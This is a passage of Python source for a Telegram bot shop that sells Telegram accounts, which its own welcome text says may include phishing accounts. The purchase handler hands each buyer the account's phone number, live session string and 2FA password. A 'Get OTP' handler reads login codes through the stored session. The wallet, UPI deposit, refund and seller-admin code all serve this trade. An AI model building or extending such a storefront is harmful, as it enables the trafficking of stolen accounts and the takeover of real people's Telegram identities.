        "session": a.get("session", ""),
        "password": a.get("password", ""),
        "charged": price,
        "sold_at": now_str,
        "otp_delivered": False,
        "otp_count": 0,
        "last_otp": "",
        "refunded": False,
    }
    users_map = load_shop_users()
    u_rec = users_map.setdefault(str(uid), {
        "id": int(uid), "name": "User", "username": "",
        "balance": new_bal, "purchases": [], "txns": [], "joined": str(datetime.now()),
    })
    u_rec.setdefault("purchases", []).append(purchased_entry)
    save_shop_users(users_map)

    return purchased_entry, new_bal


def mark_purchase_otp_delivered(uid, item_id, otp_display):
    users_map = load_shop_users()
    u_rec = users_map.get(str(uid))
    if not u_rec:
        return
    for p in u_rec.get("purchases", []):
        if str(p.get("item_id")) == str(item_id):
            p["otp_delivered"] = True
            p["otp_count"] = int(p.get("otp_count", 0)) + 1
            p["last_otp"] = otp_display
            break
    save_shop_users(users_map)


def refund_purchase_to_wallet(uid, item_id):
    users_map = load_shop_users()
    u_rec = users_map.get(str(uid))
    if not u_rec:
        return None, "Order not found."
    target_p = next((p for p in u_rec.get("purchases", []) if str(p.get("item_id")) == str(item_id)), None)
    if not target_p:
        return None, "Order not found."
    if target_p.get("refunded"):
        return None, "This order has already been refunded."
    if target_p.get("otp_delivered"):
        return None, "OTP was already received, refund is not available."

    refund_amt = float(target_p.get("charged", 0.0))
    target_p["refunded"] = True
    save_shop_users(users_map)
    new_bal = adjust_shop_balance(int(uid), refund_amt, note=f"No-OTP Refund #{item_id}")
    return {"amount": refund_amt, "balance": new_bal, "order": target_p}, None


def _order_action_buttons(order_p, back_cb):
    item_id = order_p.get("item_id", "")
    rows = []
    if order_p.get("refunded"):
        rows.append([Button.inline("↩️ Refunded", b"tgshop_noop")])
    elif order_p.get("otp_delivered"):
        rows.append([Button.inline("✅ OTP Already Received (1x Limit)", b"tgshop_noop")])
    else:
        rows.append([Button.inline("📩 Get OTP", f"tgshop_otp:{item_id}".encode())])
        rows.append([Button.inline("💸 No OTP? Refund Amount", f"tgshop_refund_self:{item_id}".encode())])
    rows.append([Button.inline("⬅️ Back", back_cb.encode() if isinstance(back_cb, str) else back_cb)])
    return rows


def shop_home_text(uid, first_name="Friend"):
    u_rec = ensure_shop_user(uid, first_name=first_name)
    bal_str = _fmt_inr(u_rec.get("balance", 0.0))
    return (
        f"👋 Hi **{first_name}** 🍃,\n\n"
        f"💎 Welcome to STORE\n"
        f"Live Telegram accounts with instant delivery.\n"
        f"⚠️ Non-guarantee / phishing accounts may be included.\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"💰 Your Wallet: ₹{bal_str}\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"⚡ Instant Delivery\n"
        f"🔒 Secure Payments\n"
        f"📈 Dynamic panel pricing\n\n"
        f"👇 Select an option:"
    )


def shop_home_menu(uid):
    cfg = get_shop_cfg()
    sup_user = _clean_support_target(cfg.get("support_username", ""))
    sup_url = f"https://t.me/{sup_user}" if sup_user else "https://t.me/Telegram"
    rows = [
        [Button.inline("📱 Telegram Accounts", b"tgshop_accs:0")],
        [Button.inline("💰 My Wallet", b"tgshop_wallet"), Button.inline("➕ Deposit", b"tgshop_deposit")],
        [Button.inline("📦 My Orders", b"tgshop_orders:0")],
        [Button.url("🆘 Support", sup_url)],
    ]
    if uid == YOUR_TELEGRAM_ID:
        rows.append([Button.inline("⚙️ Seller Admin Console", b"tgshop_admin")])
    return rows


def shop_admin_text():
    cfg = get_shop_cfg()
    stock_cnt = len(get_shop_stock())
    deps = load_json(DEPOSITS_FILE, [])
    pend_deps = [d for d in deps if d.get("status") == "pending"]
    pend_sum = sum(float(d.get("amount", 0)) for d in pend_deps)
    users_map = load_shop_users()
    active_orders = [
        p for u in users_map.values()
        for p in u.get("purchases", []) if not p.get("refunded")
    ]
    total_sold = len(active_orders)
    total_rev = sum(float(p.get("charged", 0)) for p in active_orders)
    eff_price = _effective_price(cfg)
    disc = float(cfg.get("discount_pct", 0.0))
    qr_st = "Ready ✅" if _has_qr(cfg) else "Missing ⚠️"
    sup_u = _clean_support_target(cfg.get("support_username", ""))
    store_st = "🟢 OPEN" if cfg.get("store_open", True) else "🔴 LOCKED"
    alert_st = "🔔 ON" if cfg.get("sale_notify", True) else "🔕 OFF"

    return (
        f"⚙️ **SELLER COMMAND CENTER**\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🏪 **Store:** {store_st} | {alert_st}\n"
        f"📦 **Stock:** `{stock_cnt}` | 🛍 **Sold:** `{total_sold}`\n"
        f"📈 **Net Revenue:** `₹{_fmt_price_num(total_rev)}` | 👥 **Users:** `{len(users_map)}`\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🏷 **Base Rate:** `₹{_fmt_price_num(cfg['account_price'])}` | **Offer:** `{_fmt_price_num(disc)}%`\n"
        f"💵 **Active Price:** `₹{_fmt_price_num(eff_price)}` ({cfg['country_flag']} {cfg['country_label']})\n"
        f"💳 **UPI:** `{cfg['upi_id']}` | 🖼 **QR:** `{qr_st}`\n"
        f"💬 **Support:** `@{sup_u}`\n"
        f"📥 **Pending Deposits:** `{len(pend_deps)}` (`₹{_fmt_price_num(pend_sum)}`)"
    )


def shop_admin_menu():
    return [
        [Button.inline("🏷 Set Price", b"tgsa_price"), Button.inline("🎁 Set Discount %", b"tgsa_disc")],
        [Button.inline("💳 Set UPI ID", b"tgsa_upi"), Button.inline("💬 Set Support", b"tgsa_support")],
        [Button.inline("🖼 Upload QR", b"tgsa_qr"), Button.inline("🗑 Delete QR", b"tgsa_del_qr")],
        [Button.inline("💰 Adjust Balance", b"tgsa_addbal"), Button.inline("🔎 User Inspector", b"tgsa_user_lookup")],
        [Button.inline("↩️ Refund Order", b"tgsa_refund_order"), Button.inline("📥 Pending Deposits", b"tgsa_deps")],
        [Button.inline("📣 Broadcast All", b"tgsa_broadcast"), Button.inline("🔒 Lock / Open Store", b"tgsa_toggle_store")],
        [Button.inline("🔔 Sale Alerts", b"tgsa_toggle_alert"), Button.inline("👁 Buyer Preview", b"tgshop_home")],
    ]


async def _cleanup_shop_media(uid, extra_msg_id=None):
    st = _shop_panels.setdefault(uid, {"panel_msg_id": None, "media_msg_ids": []})
    ids = list(st.get("media_msg_ids") or [])
    if extra_msg_id and extra_msg_id not in ids:
        ids.append(extra_msg_id)
    for mid in ids:
        try:
            await seller_bot.delete_messages(uid, [mid])
        except Exception:
            pass
    st["media_msg_ids"] = []


async def _tgshop_edit_or_send(event, text, buttons, file=None):
    uid = event.sender_id
    st = _shop_panels.setdefault(uid, {"panel_msg_id": None, "media_msg_ids": []})
    ev_msg_id = getattr(getattr(event, "message", None), "id", None)

    if file:
        # Delete the previous text panel so photo+caption+buttons stay together cleanly
        old_panel = st.get("panel_msg_id")
        if old_panel and old_panel != ev_msg_id:
            try:
                await seller_bot.delete_messages(uid, [old_panel])
            except Exception:
                pass
        try:
            await event.delete()
        except Exception:
            pass
        sent = await event.respond(text, file=file, buttons=buttons, parse_mode="md")
        st["media_msg_ids"] = [sent.id] if sent else []
        st["panel_msg_id"] = None
        return sent

    # Moving to a text screen: remove any leftover QR/media message first
    await _cleanup_shop_media(uid, extra_msg_id=ev_msg_id if getattr(getattr(event, "message", None), "photo", None) else None)

    if getattr(getattr(event, "message", None), "photo", None):
        try:
            await event.delete()
        except Exception:
            pass
        sent = await event.respond(text, buttons=buttons, parse_mode="md")
        st["panel_msg_id"] = sent.id if sent else None
        return sent

    try:
        edited = await event.edit(text, buttons=buttons, parse_mode="md")
        if ev_msg_id:
            st["panel_msg_id"] = ev_msg_id
        return edited
    except errors.MessageNotModifiedError:
        if ev_msg_id:
            st["panel_msg_id"] = ev_msg_id
        return None
    except Exception:
        sent = await event.respond(text, buttons=buttons, parse_mode="md")
        st["panel_msg_id"] = sent.id if sent else None
        return sent


async def _send_shop_panel(uid, text, buttons, file=None):
    st = _shop_panels.setdefault(uid, {"panel_msg_id": None, "media_msg_ids": []})
    if file:
        await _cleanup_shop_media(uid)
        if st.get("panel_msg_id"):
            try:
                await seller_bot.delete_messages(uid, [st["panel_msg_id"]])
            except Exception:
                pass
            st["panel_msg_id"] = None
        sent = await seller_bot.send_file(uid, file=file, caption=text, buttons=buttons, parse_mode="md")
        st["media_msg_ids"] = [sent.id] if sent else []
        return sent

    await _cleanup_shop_media(uid)
    if st.get("panel_msg_id"):
        try:
            await seller_bot.delete_messages(uid, [st["panel_msg_id"]])
        except Exception:
            pass
    sent = await seller_bot.send_message(uid, text, buttons=buttons, parse_mode="md")
    st["panel_msg_id"] = sent.id if sent else None
    return sent


@seller_bot.on(events.NewMessage(pattern="/start"))
async def tgshop_on_start(event):
    uid = event.sender_id
    SHOP_STATE.pop(uid, None)
    sender = await event.get_sender()
    fname = getattr(sender, "first_name", None) or "Friend"
    uname = getattr(sender, "username", None) or ""
    ensure_shop_user(uid, first_name=fname, username=uname)
    await _send_shop_panel(uid, shop_home_text(uid, first_name=fname), shop_home_menu(uid))


@seller_bot.on(events.NewMessage(pattern="/seller"))
async def tgshop_on_seller_cmd(event):
    if event.sender_id == YOUR_TELEGRAM_ID:
        SHOP_STATE.pop(event.sender_id, None)
        await _send_shop_panel(event.sender_id, shop_admin_text(), shop_admin_menu())


@seller_bot.on(events.CallbackQuery())
async def tgshop_on_cb(event):
    uid = event.sender_id
    data = event.data.decode()
    sender = await event.get_sender()
    fname = getattr(sender, "first_name", None) or "Friend"
    uname = getattr(sender, "username", None) or ""
    ensure_shop_user(uid, first_name=fname, username=uname)

    if data == "tgshop_noop":
        return await event.answer("This option is no longer available.", alert=True)

    if data == "tgshop_home":
        SHOP_STATE.pop(uid, None)
        await event.answer()
        return await _tgshop_edit_or_send(event, shop_home_text(uid, first_name=fname), shop_home_menu(uid))

    if data.startswith("tgshop_accs:"):
        page = _si(data.split(":", 1)[1], 0)
        cfg = get_shop_cfg()
        await event.answer()

        if not cfg.get("store_open", True) and uid != YOUR_TELEGRAM_ID:
            return await _tgshop_edit_or_send(
                event,
                "🔴 Store is currently closed. Please try again later.",
                [[Button.inline("⬅️ Back", b"tgshop_home")]],
            )

        price = _effective_price(cfg)
        price_str = _fmt_price_num(price)
        flag = cfg.get("country_flag", "🇮🇳")
        country = cfg.get("country_label", "India")
        code_tag = "IN" if country.lower() == "india" else country[:2].upper()

        stock = get_shop_stock()
        if not stock:
            return await _tgshop_edit_or_send(
                event,
                f"📭 No accounts available for {flag} **{country}** right now.",
                [[Button.inline("🔄 Refresh", b"tgshop_accs:0"), Button.inline("⬅️ Back", b"tgshop_home")]],
            )

        per_page = 6
        max_page = max(0, (len(stock) - 1) // per_page)
        page = max(0, min(page, max_page))
        chunk = stock[page * per_page:(page + 1) * per_page]

        rows = []
        for slot_no, (real_idx, _acc) in enumerate(chunk, start=page * per_page + 1):
            rows.append([
                Button.inline(
                    f"{flag} Account #{slot_no} • ₹{price_str} ({code_tag})",
                    f"tgshop_buy:{real_idx}:{page}".encode(),
                )
            ])

        nav = []
        if page > 0:
            nav.append(Button.inline("⬅️ Prev", f"tgshop_accs:{page - 1}".encode()))
        if (page + 1) * per_page < len(stock):
            nav.append(Button.inline("Next ➡️", f"tgshop_accs:{page + 1}".encode()))
        if nav:
            rows.append(nav)

        rows.append([
            Button.inline("🔄 Refresh", f"tgshop_accs:{page}".encode()),
            Button.inline("⬅️ Back", b"tgshop_home"),
        ])

        txt = (
            f"🛒 **Buy Account** ({flag} {country})\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💵 **Price:** `₹{price_str}`\n\n"
            f"Select an account below to buy:"
        )
        return await _tgshop_edit_or_send(event, txt, rows)

    if data.startswith("tgshop_buy:"):
        _, idx_s, page_s = data.split(":")
        real_idx = _si(idx_s, -1)
        page = _si(page_s, 0)
        cfg = get_shop_cfg()
        if not cfg.get("store_open", True) and uid != YOUR_TELEGRAM_ID:
            return await event.answer("Store is currently closed.", alert=True)

        price = _effective_price(cfg)
        purchased, info = buy_single_shop_account(uid, real_idx, price)
        if not purchased:
            if str(info).startswith("INSUFFICIENT_BALANCE:"):
                cur_bal = str(info).split(":", 1)[1]
                await event.answer(f"Insufficient balance! Wallet: ₹{_fmt_inr(cur_bal)}, Price: ₹{_fmt_price_num(price)}", alert=True)
                return await _tgshop_edit_or_send(
                    event,
                    f"💰 **Your Wallet:** `₹{_fmt_inr(cur_bal)}`\n💵 **Required:** `₹{_fmt_price_num(price)}`\n\nPlease add funds via **+ Deposit** first.",
                    [[Button.inline("➕ Deposit", b"tgshop_deposit"), Button.inline("⬅️ Back", f"tgshop_accs:{page}".encode())]],
                )
            await event.answer(str(info), alert=True)
            return await _tgshop_edit_or_send(
                event,
                f"⚠️ {info}",
                [[Button.inline("🔄 Refresh", f"tgshop_accs:{page}".encode()), Button.inline("⬅️ Back", b"tgshop_home")]],
            )

        await event.answer("Account delivered! ✅", alert=True)
        item_id = purchased["item_id"]
        order_no = purchased.get("order_no", "")
        sess_str = purchased.get("session", "")
        dc_id = purchased.get("dc", "-")
        phone_str = purchased.get("phone", "")
        pwd_str = (purchased.get("password") or "").strip()
        pwd_line = f"🔐 **2FA:** `{pwd_str}`\n" if pwd_str else ""

        success_txt = (
            f"✅ **Account Purchased (`#{order_no}`)**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🆔 **Item:** `{item_id}` | 💵 `₹{_fmt_price_num(purchased.get('charged', price))}`\n"
            f"📱 **Phone:** `{phone_str}` | 🌐 **DC:** `{dc_id}`\n"
            f"{pwd_line}\n"
            f"🔑 **Session:**\n"
            f"`{sess_str}`\n\n"
            f"• OTP is available **1 time** (you can press **Get OTP** until received).\n"
            f"• If no OTP arrives, tap **No OTP? Refund Amount** to get refunded."
        )
        btns = _order_action_buttons(purchased, "tgshop_home")

        if cfg.get("sale_notify", True) and YOUR_TELEGRAM_ID and uid != YOUR_TELEGRAM_ID:
            try:
                u_tag = f"@{uname}" if uname else f"`{uid}`"
                await seller_bot.send_message(
                    YOUR_TELEGRAM_ID,
                    f"💸 **Sale (`#{order_no}` | Item `{item_id}`)** | 📱 `{phone_str}` | ₹{_fmt_price_num(purchased.get('charged', price))} | {u_tag}",
                    parse_mode="md",
                )
            except Exception:
                pass

        return await _tgshop_edit_or_send(event, success_txt, btns)

    if data.startswith("tgshop_otp:"):
        item_id = data.split(":", 1)[1]
        users_map = load_shop_users()
        u_rec = users_map.get(str(uid), {})
        target_p = next((p for p in u_rec.get("purchases", []) if str(p.get("item_id")) == str(item_id)), None)

        if not target_p:
            return await event.answer("Order not found.", alert=True)
        if target_p.get("refunded"):
            return await event.answer("This order has been refunded.", alert=True)
        if target_p.get("otp_delivered"):
            return await event.answer("OTP was already delivered once.", alert=True)

        await event.answer("Fetching OTP...")
        res = await _fetch_latest_otp_from_session(target_p)
        if not res.get("ok"):
            return await event.answer(
                res.get("error", "No OTP yet. Try again or use Refund."),
                alert=True,
            )

        code_val = res.get("code")
        if not code_val:
            return await event.answer("No OTP code found in message. Try again.", alert=True)

        phone_val = target_p.get("phone") or ""
        msg_time = res.get("time") or ""
        mark_purchase_otp_delivered(uid, item_id, f"{code_val} ({msg_time})")

        otp_txt = (
            f"📩 Verification Code\n\n"
            f"📱 Phone: {phone_val}\n"
            f"# {code_val}"
        )
        return await event.respond(
            otp_txt,
            buttons=[[Button.inline("⬅️ Back", b"tgshop_home")]],
        )

    if data.startswith("tgshop_refund_self:"):
        item_id = data.split(":", 1)[1]
        res_ref, err_ref = refund_purchase_to_wallet(uid, item_id)
        if err_ref:
            return await event.answer(err_ref, alert=True)

        ref_amt = _fmt_price_num(res_ref["amount"])
        new_bal_str = _fmt_inr(res_ref["balance"])
        ord_obj = res_ref["order"]
        await event.answer(f"₹{ref_amt} refunded to your wallet!", alert=True)
        return await _tgshop_edit_or_send(
            event,
            f"↩️ **Amount Refunded**\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📱 **Phone:** `{ord_obj.get('phone')}`\n"
            f"💵 **Refunded:** `₹{ref_amt}`\n"
            f"💰 **Your Wallet:** `₹{new_bal_str}`",
            [[Button.inline("⬅️ Back", b"tgshop_home")]],
        )

    if data == "tgshop_wallet":
        u_rec = ensure_shop_user(uid, first_name=fname, username=uname)
        bal_str = _fmt_inr(u_rec.get("balance", 0.0))
        return await _tgshop_edit_or_send(
            event,
            f"💰 **Your Wallet:** `₹{bal_str}`",
            [[Button.inline("➕ Deposit", b"tgshop_deposit"), Button.inline("⬅️ Back", b"tgshop_home")]],
        )

    if data == "tgshop_deposit":
        SHOP_STATE[uid] = {"mode": "await_deposit_amount"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "➕ **Deposit**\n━━━━━━━━━━━━━━━━━━━━\nEnter the amount (₹) you want to deposit:",
            [[Button.inline("⬅️ Back", b"tgshop_home")]],
        )

    if data == "tgshop_dep_upload_prompt":
        st = SHOP_STATE.get(uid) or {}
        did = st.get("dep_id") or f"DEP-{uuid.uuid4().hex[:6].upper()}"
        amt = float(st.get("amount", 0))
        SHOP_STATE[uid] = {"mode": "await_deposit_proof", "dep_id": did, "amount": amt}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            f"📤 **Upload Screenshot (`{did}`)**\n━━━━━━━━━━━━━━━━━━━━\n💵 **Amount:** `₹{_fmt_price_num(amt)}`\n\nSend your payment **Screenshot** now:",
            [[Button.inline("⬅️ Back", b"tgshop_home")]],
        )

    if data.startswith("tgshop_orders:"):
        page = _si(data.split(":", 1)[1], 0)
        u_rec = ensure_shop_user(uid, first_name=fname, username=uname)
        purchases = list(reversed(u_rec.get("purchases", [])))
        await event.answer()
        if not purchases:
            return await _tgshop_edit_or_send(
                event,
                "📦 **Order History**\n\nNo accounts purchased yet.",
                [[Button.inline("⬅️ Back", b"tgshop_home")]],
            )

        per_page = 8
        max_p = max(0, (len(purchases) - 1) // per_page)
        page = max(0, min(page, max_p))
        chunk = purchases[page * per_page:(page + 1) * per_page]

        rows = []
        for idx, p in enumerate(chunk, start=page * per_page + 1):
            ord_no = p.get("order_no") or (8000 + idx)
            item_id = p.get("item_id", "")
            price_num = _fmt_price_num(p.get("charged", 0))
            icon = "↩️" if p.get("refunded") else "✅"
            rows.append([
                Button.inline(
                    f"{icon} #{ord_no} | Item {item_id} (₹{price_num})",
                    f"tgshop_order_detail:{item_id}:{page}".encode(),
                )
            ])

        nav = []
        if page > 0:
            nav.append(Button.inline("⬅️ Prev", f"tgshop_orders:{page - 1}".encode()))
        if (page + 1) * per_page < len(purchases):
            nav.append(Button.inline("Next ➡️", f"tgshop_orders:{page + 1}".encode()))
        if nav:
            rows.append(nav)
        rows.append([Button.inline("⬅️ Back", b"tgshop_home")])

        return await _tgshop_edit_or_send(
            event,
            "📦 **Order History**\n\nSelect an order to view details:",
            rows,
        )

    if data.startswith("tgshop_order_detail:"):
        parts = data.split(":")
        item_id = parts[1]
        page = _si(parts[2], 0) if len(parts) > 2 else 0
        u_rec = ensure_shop_user(uid, first_name=fname, username=uname)
        target_p = next((p for p in u_rec.get("purchases", []) if str(p.get("item_id")) == str(item_id)), None)
        await event.answer()
        if not target_p:
            return await _tgshop_edit_or_send(
                event,
                "⚠️ Order not found.",
                [[Button.inline("⬅️ Back", f"tgshop_orders:{page}".encode())]],
            )

        ord_no = target_p.get("order_no") or "-"
        price_str = _fmt_price_num(target_p.get("charged", 0))
        st_tag = " [REFUNDED]" if target_p.get("refunded") else (" [OTP USED]" if target_p.get("otp_delivered") else "")
        pwd_o = f"\n🔐 **2FA:** `{target_p['password']}`" if target_p.get("password") else ""
        detail_txt = (
            f"📦 **Order `#{ord_no}` | Item `{item_id}` (`₹{price_str}`)**{st_tag}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📱 **Phone:** `{target_p.get('phone')}` | 🌐 **DC:** `{target_p.get('dc')}`{pwd_o}\n\n"
            f"🔑 **Session:**\n`{target_p.get('session')}`"
        )
        return await _tgshop_edit_or_send(
            event,
            detail_txt,
            _order_action_buttons(target_p, f"tgshop_orders:{page}"),
        )

    if data == "tgshop_admin":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE.pop(uid, None)
        await event.answer()
        return await _tgshop_edit_or_send(event, shop_admin_text(), shop_admin_menu())

    if data == "tgsa_price":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE[uid] = {"mode": "set_price"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "🏷 **SET BASE ACCOUNT PRICE**\n━━━━━━━━━━━━━━━━━━━━━━\nEnter new price in ₹ (e.g. `22.1` or `45`):",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_disc":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE[uid] = {"mode": "set_disc"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "🎁 **SET DISCOUNT PERCENTAGE**\n━━━━━━━━━━━━━━━━━━━━━━\nEnter discount % (`0` to disable, e.g. `10`):",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_upi":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE[uid] = {"mode": "set_upi"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "💳 **SET UPI ID**\n━━━━━━━━━━━━━━━━━━━━━━\nEnter new UPI ID:",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_support":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        cfg = get_shop_cfg()
        SHOP_STATE[uid] = {"mode": "set_support"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            f"💬 **SET SUPPORT HANDLE**\n━━━━━━━━━━━━━━━━━━━━━━\nCurrent: `@{_clean_support_target(cfg.get('support_username', ''))}`\n\nEnter new username or link:",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_toggle_store":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        cfg = get_shop_cfg()
        cfg["store_open"] = not cfg.get("store_open", True)
        save_shop_cfg(cfg)
        await event.answer(f"Store: {'OPEN' if cfg['store_open'] else 'LOCKED'}", alert=True)
        return await _tgshop_edit_or_send(event, shop_admin_text(), shop_admin_menu())

    if data == "tgsa_toggle_alert":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        cfg = get_shop_cfg()
        cfg["sale_notify"] = not cfg.get("sale_notify", True)
        save_shop_cfg(cfg)
        await event.answer(f"Sale Alerts: {'ON' if cfg['sale_notify'] else 'OFF'}", alert=True)
        return await _tgshop_edit_or_send(event, shop_admin_text(), shop_admin_menu())

    if data == "tgsa_qr":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE[uid] = {"mode": "set_qr"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "🖼 **UPLOAD PAYMENT QR**\n━━━━━━━━━━━━━━━━━━━━━━\nSend the QR code image:",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_del_qr":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        cfg = get_shop_cfg()
        cfg["qr_file_id"] = ""
        cfg["qr_path"] = ""
        save_shop_cfg(cfg)
        for p in (SHOP_QR_PATH, "/tmp/shop_qr.jpg"):
            try:
                if os.path.exists(p):
                    os.remove(p)
            except Exception:
                pass
        await event.answer("QR deleted", alert=True)
        return await _tgshop_edit_or_send(event, shop_admin_text(), shop_admin_menu())

    if data == "tgsa_addbal":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE[uid] = {"mode": "admin_addbal"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "💰 **ADJUST USER BALANCE**\n━━━━━━━━━━━━━━━━━━━━━━\nSend `<User_ID> <Amount>` (`100` to add, `-50` to deduct):",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_user_lookup":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE[uid] = {"mode": "admin_user_lookup"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "🔎 **USER INSPECTOR**\n━━━━━━━━━━━━━━━━━━━━━━\nSend target **User ID**:",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_refund_order":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE[uid] = {"mode": "admin_refund_order"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "↩️ **REFUND ORDER**\n━━━━━━━━━━━━━━━━━━━━━━\nSend `<User_ID> <Order_ID>`:",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_broadcast":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        SHOP_STATE[uid] = {"mode": "admin_broadcast"}
        await event.answer()
        return await _tgshop_edit_or_send(
            event,
            "📣 **BROADCAST TO BUYERS**\n━━━━━━━━━━━━━━━━━━━━━━\nEnter broadcast message:",
            [[Button.inline("⬅️ Back", b"tgshop_admin")]],
        )

    if data == "tgsa_deps":
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        deps = [d for d in load_json(DEPOSITS_FILE, []) if d.get("status") == "pending"]
        await event.answer()
        if not deps:
            return await _tgshop_edit_or_send(event, "✅ No pending deposits.", shop_admin_menu())
        rows = []
        for d in deps[:8]:
            rows.append([
                Button.inline(f"✅ {d['id']} (₹{_fmt_price_num(d['amount'])})", f"tgsa_dep_ok:{d['id']}".encode()),
                Button.inline("❌ Reject", f"tgsa_dep_no:{d['id']}".encode()),
            ])
        rows.append([Button.inline("⬅️ Back", b"tgshop_admin")])
        return await _tgshop_edit_or_send(event, f"📥 **PENDING DEPOSITS (`{len(deps)}`)**", rows)

    if data.startswith("tgsa_dep_ok:"):
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        did = data.split(":", 1)[1]
        deps = load_json(DEPOSITS_FILE, [])
        target = next((d for d in deps if d.get("id") == did), None)
        if not target or target.get("status") != "pending":
            return await event.answer("Deposit already processed.", alert=True)
        amt = float(target.get("amount", 0))
        b_uid = int(target.get("user_id", 0))
        new_bal = adjust_shop_balance(b_uid, amt, note=f"Deposit {did}")
        for d in deps:
            if d.get("id") == did:
                d["status"] = "approved"
        save_json(DEPOSITS_FILE, deps)
        await event.answer(f"₹{_fmt_price_num(amt)} Approved!", alert=True)
        try:
            await seller_bot.send_message(
                b_uid,
                f"✅ **Funds Added (`{did}`)**\n💰 Your Wallet: `₹{_fmt_inr(new_bal)}`",
                buttons=[[Button.inline("⬅️ Back", b"tgshop_home")]],
                parse_mode="md",
            )
        except Exception:
            pass
        return await _tgshop_edit_or_send(event, shop_admin_text(), shop_admin_menu())

    if data.startswith("tgsa_dep_no:"):
        if uid != YOUR_TELEGRAM_ID:
            return await event.answer("Unauthorized", alert=True)
        did = data.split(":", 1)[1]
        deps = load_json(DEPOSITS_FILE, [])
        target = next((d for d in deps if d.get("id") == did), None)
        if not target:
            return await event.answer("Deposit not found.", alert=True)
        for d in deps:
            if d.get("id") == did:
                d["status"] = "rejected"
        save_json(DEPOSITS_FILE, deps)
        await event.answer("Deposit Rejected", alert=True)
        try:
            await seller_bot.send_message(int(target.get("user_id", 0)), f"❌ Deposit `{did}` rejected.", parse_mode="md")
        except Exception:
            pass
        return await _tgshop_edit_or_send(event, shop_admin_text(), shop_admin_menu())


@seller_bot.on(events.NewMessage())
async def tgshop_on_msg(event):
    uid = event.sender_id
    txt = (event.raw_text or "").strip()
    if txt.startswith("/"):
        return
    st = SHOP_STATE.get(uid)
    if not st:
        return

    mode = st.get("mode")

    if uid == YOUR_TELEGRAM_ID and mode == "set_price":
        val = _parse_amount(txt)
        if val is None:
            return await event.respond("❌ Enter a valid price (e.g. `22.1` or `45`).")
        cfg = get_shop_cfg()
        cfg["account_price"] = val
        save_shop_cfg(cfg)
        SHOP_STATE.pop(uid, None)
        return await _send_shop_panel(uid, f"✅ Base price updated: `₹{_fmt_price_num(val)}`", shop_admin_menu())

    if uid == YOUR_TELEGRAM_ID and mode == "set_disc":
        val = _parse_amount(txt) if txt.strip() != "0" else 0.0
        if val is None or val < 0 or val >= 95:
            return await event.respond("❌ Enter a valid discount % between `0` and `94`.")
        cfg = get_shop_cfg()
        cfg["discount_pct"] = float(val)
        save_shop_cfg(cfg)
        SHOP_STATE.pop(uid, None)
        return await _send_shop_panel(
            uid,
            f"✅ Discount updated: `{_fmt_price_num(val)}%` (Active Rate: `₹{_fmt_price_num(_effective_price(cfg))}`)",
            shop_admin_menu(),
        )

    if uid == YOUR_TELEGRAM_ID and mode == "set_upi":
        if not txt:
            return await event.respond("❌ Enter a valid UPI ID.")
        cfg = get_shop_cfg()
        cfg["upi_id"] = txt
        save_shop_cfg(cfg)
        SHOP_STATE.pop(uid, None)
        return await _send_shop_panel(uid, f"✅ UPI ID updated: `{txt}`", shop_admin_menu())

    if uid == YOUR_TELEGRAM_ID and mode == "set_support":
        cleaned = _clean_support_target(txt)
        if not cleaned:
            return await event.respond("❌ Enter a valid support username.")
        cfg = get_shop_cfg()
        cfg["support_username"] = cleaned
        save_shop_cfg(cfg)
        SHOP_STATE.pop(uid, None)
        return await _send_shop_panel(uid, f"✅ Support updated: `@{cleaned}`", shop_admin_menu())

